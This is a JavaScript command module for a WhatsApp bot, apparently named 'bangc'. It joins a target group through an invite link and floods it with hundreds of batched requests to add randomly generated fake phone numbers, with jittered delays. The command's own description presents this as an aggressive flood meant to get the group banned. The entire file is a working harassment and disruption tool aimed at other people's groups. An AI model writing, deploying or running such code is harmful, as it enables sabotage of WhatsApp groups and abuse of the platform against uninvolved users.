// language: JavaScript, file: commands/hijack/bangc.js
'use strict';

const sleep     = (ms) => new Promise(r => setTimeout(r, ms));
const yieldLoop = ()   => new Promise(r => setImmediate(r));
const rand      = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;

const PREFIXES = [
    '1', '2', '7', '20', '27', '31', '32', '33', '34', '39',
    '40', '41', '43', '44', '45', '46', '47', '48', '49',
    '51', '52', '53', '54', '55', '56', '57', '58', '60', '61',
    '62', '63', '64', '65', '66', '81', '82', '84', '86', '90',
    '91', '92', '93', '94', '95', '98', '212', '213', '216',
    '218', '220', '221', '233', '234', '254', '255', '256', '260'
];

function fakeJid() {
    const prefix = PREFIXES[rand(0, PREFIXES.length - 1)];
    const len = rand(8, 10);
    let num = '';
    for (let i = 0; i < len; i++) num += rand(0, 9);
    if (num[0] === '0') num = '1' + num.slice(1);
    return `${prefix}${num}@s.whatsapp.net`;
}

async function resolveGroupJid(sock, raw) {
    if (!raw) return null;
    let g = String(raw).trim();
    if (g.endsWith('@g.us')) return g;

    let code = g;
    if (code.includes('/')) code = code.split('/').pop();
    if (code.includes('?')) code = code.split('?')[0];
    code = code.trim();

    try { const j = await sock.groupAcceptInvite(code); if (j) return j; } catch {}
    try { const inf = await sock.groupGetInviteInfo(code); if (inf?.id) return inf.id; } catch {}
    return null;
}

async function runAddFlood(sock, target, log, opts = {}) {
    const {
        rounds    = 250,
        batchSize = 10,
        minDelay  = 80,
        maxDelay  = 220,
        burst     = 3,
    } = opts;

    let meta;
    try {
        meta = await sock.groupMetadata(target);
    } catch (e) {
        log?.(`[bangc] metadata fail: ${e.message}`);
        return { ok: false, reason: e.message };
    }
    if (!meta?.participants) {
        return { ok: false, reason: 'no metadata' };
    }

    log?.(`[bangc] START target=${target} size=${meta.participants.length} rounds=${rounds}`);

    let ok = 0, fail = 0;
    const started = Date.now();

    for (let i = 0; i < rounds; i++) {
        const jobs = [];
        for (let b = 0; b < burst; b++) {
            const batch = Array.from({ length: batchSize }, fakeJid);
            jobs.push(
                sock.groupParticipantsUpdate(target, batch, 'add')
                    .then(() => { ok++; })
                    .catch((e) => { fail++; if (fail <= 20) log?.(`[bangc] err: ${e.message}`); })
            );
        }

        await Promise.allSettled(jobs);

        if ((i + 1) % 25 === 0) {
            log?.(`[bangc] round ${i + 1}/${rounds} — ok=${ok} fail=${fail}`);
        }

        await sleep(rand(minDelay, maxDelay));
        await yieldLoop();
    }

    const elapsed = ((Date.now() - started) / 1000).toFixed(1);
    log?.(`[bangc] DONE rounds=${rounds} burst=${burst} batch=${batchSize} total=${rounds * burst * batchSize} ok=${ok} fail=${fail} in ${elapsed}s`);

    return {
        ok: true,
        target,
        groupSubject: meta.subject || '',
        groupSize: meta.participants.length,
        rounds,
        burst,
        batchSize,
        sent: ok,
        failed: fail,
        elapsed,
    };
}

module.exports = {
    name    : 'bangc',
    aliases : ['groupban', 'gban', 'killgc', 'gcban'],
    category: 'bug',
    desc    : '💀 ɢʀᴏᴜᴘ ʙᴀɴ — ᴀɢɢʀᴇssɪᴠᴇ ꜰᴀᴋᴇ ᴊɪᴅ ꜰʟᴏᴏᴅ',
    usage   : '.bangc <group_link | group_jid>',
    ownerOnly: false,

    async execute(sock, msg, args, ctx) {
        const s = ctx.settings || {};
        const footer = s.FOOTER || '';
        const reply = ctx.reply
            ? (t) => ctx.reply(t)
            : (t) => sock.sendMessage(ctx.from || msg.key.remoteJid, { text: t }, { quoted: msg });

        const rawTarget = args?.[0] || (String(ctx.from || '').endsWith('@g.us') ? ctx.from : null);
        if (!rawTarget) {
            return reply(`❌ ᴜsᴀɢᴇ: ${s.prefix || '.'}bangc <ɢʀᴏᴜᴘ_ʟɪɴᴋ | ɢʀᴏᴜᴘ_ᴊɪᴅ>${footer}`);
        }

        const groupJid = await resolveGroupJid(sock, rawTarget);
        if (!groupJid || !groupJid.endsWith('@g.us')) {
            return reply(`❌ ᴄᴏᴜʟᴅ ɴᴏᴛ ʀᴇsᴏʟᴠᴇ ɢʀᴏᴜᴘ.${footer}`);
        }

        const chat = ctx.from || msg.key.remoteJid;
        let statusMsg = null;
        try {
            statusMsg = await sock.sendMessage(chat, {
                text: `💀 ᴀɢɢʀᴇssɪᴠᴇ ꜰᴀᴋᴇ-ᴊɪᴅ ꜰʟᴏᴏᴅ sᴛᴀʀᴛɪɴɢ...\n🎯 ${groupJid}`
            }, { quoted: msg });
        } catch {}

        try {
            const summary = await runAddFlood(sock, groupJid, (m) => console.error(m), {
                rounds: 250,
                batchSize: 10,
                minDelay: 80,
                maxDelay: 220,
                burst: 3,
            });

            if (!summary?.ok) {
                const errText = `❌ ʙᴀɴɢᴄ ꜰᴀɪʟᴇᴅ: ${summary?.reason || 'unknown'}${footer}`;
                if (statusMsg?.key) {
                    await sock.sendMessage(chat, { text: errText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
                } else {
                    await reply(errText);
                }
                return;
            }

            const finalText =
                `╭═══〘 💀 ɢʀᴏᴜᴘ ʙᴀɴ 〙═══⊷❍\n` +
                `┃✰│✅ ᴀɢɢʀᴇssɪᴠᴇ ꜰʟᴏᴏᴅ ᴄᴏᴍᴘʟᴇᴛᴇ\n` +
                `┃✰│🎯 ${summary.target}\n` +
                `┃✰│👥 ɢʀᴏᴜᴘ sɪᴢᴇ: ${summary.groupSize}\n` +
                `┃✰│📦 ${summary.rounds} × ${summary.burst} ʙᴜʀsᴛ × ${summary.batchSize} ᴊɪᴅs\n` +
                `┃✰│✅ sᴇɴᴛ: ${summary.sent}\n` +
                `┃✰│❌ ꜰᴀɪʟ: ${summary.failed}\n` +
                `┃✰│⏱️ ${summary.elapsed}s\n` +
                `┃✰│ᴘᴏᴡᴇʀᴇᴅ ʙʏ 𝙼𝙰𝙳𝙰𝚁𝙰𝐃𝙴𝐕\n` +
                `╰──────────────────${footer}`;

            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: finalText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(finalText);
            }
        } catch (e) {
            console.error('[bangc]', e);
            const errText = `❌ ʙᴀɴɢᴄ ꜰᴀɪʟᴇᴅ\n> ${e.message}${footer}`;
            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: errText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(errText);
            }
        }
    },
};